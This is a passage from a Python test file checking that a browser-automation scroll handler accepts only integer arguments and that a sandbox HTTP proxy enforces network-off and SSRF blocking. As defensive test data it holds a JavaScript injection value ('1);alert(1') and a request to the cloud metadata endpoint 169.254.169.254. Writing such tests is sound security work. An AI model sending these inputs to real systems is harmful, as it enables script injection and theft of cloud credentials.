            ("up", -5, "window.scrollBy(0, 5)"),
            ("left", 300, "window.scrollBy(-300, 0)"),
            ("left", -40, "window.scrollBy(40, 0)"),
            ("right", 120, "window.scrollBy(120, 0)"),
            ("down", -20, "window.scrollBy(0, -20)"),
        ],
    )
    async def test_scroll_sign_is_computed_not_concatenated(
        self, bridge, session, direction, amount, expected
    ):
        commands = await bridge._handle_scroll(
            session, {"direction": direction, "amount": amount}
        )
        assert commands[0].target == expected

    @pytest.mark.anyio
    async def test_scroll_runs_fixed_script_with_numeric_arguments(
        self, bridge, session
    ):
        page = _RecordingPage()
        session._page = page

        for amount in (250, 900):
            [command] = await bridge._handle_scroll(
                session, {"direction": "up", "amount": amount}
            )
            command.wait_for_timeout_ms = 0
            await bridge._execute_single_command(session, command)

        scripts = {expression for expression, _ in page.evaluations}
        assert len(scripts) == 1, scripts
        assert [arg for _, arg in page.evaluations] == [[0, -250], [0, -900]]

    @pytest.mark.anyio
    @pytest.mark.parametrize("value", ["1);alert(1", True, 1.5, None])
    async def test_scroll_command_requires_integer_value(self, bridge, session, value):
        page = _RecordingPage()
        session._page = page

        with pytest.raises(ValueError, match="integer"):
            await bridge._execute_single_command(
                session,
                PlaywrightCommand(
                    command_type=CommandType.SCROLL, target="", value=value
                ),
            )
        assert page.evaluations == []

    @pytest.mark.anyio
    async def test_scroll_command_with_integer_value_runs(self, bridge, session):
        page = _RecordingPage()
        session._page = page

        await bridge._execute_single_command(
            session,
            PlaywrightCommand(command_type=CommandType.SCROLL, target="", value=400),
        )

        assert [arg for _, arg in page.evaluations] == [[0, 400]]


class TestSandboxHttpProxyGuard:
    @pytest.fixture
    def engine(self):
        return BehavioralSandboxEngine(redis_url="redis://localhost:6379")

    @pytest.mark.anyio
    async def test_network_access_flag_is_enforced(self, engine):
        result = await engine._execute_http_proxy(
            "http_get",
            {"url": "https://example.com/"},
            False,
            5,
            network_access=False,
        )
        assert result["success"] is False
        assert "network_access is disabled" in result["error"]

    @pytest.mark.anyio
    async def test_ssrf_target_blocked_even_with_network_access(self, engine):
        result = await engine._execute_http_proxy(
            "http_get",
            {"url": "http://169.254.169.254/latest/meta-data/"},
            False,
            5,
            network_access=True,
        )
        assert result["success"] is False
        assert "request blocked" in result["error"]

    @pytest.mark.anyio
    async def test_dry_run_never_touches_the_network(self, engine):
        result = await engine._execute_http_proxy(
            "http_get",
            {"url": "http://169.254.169.254/latest/meta-data/"},
            True,
            5,
            network_access=False,
        )
        assert result["success"] is True
        assert result["output"]["dry_run"] is True
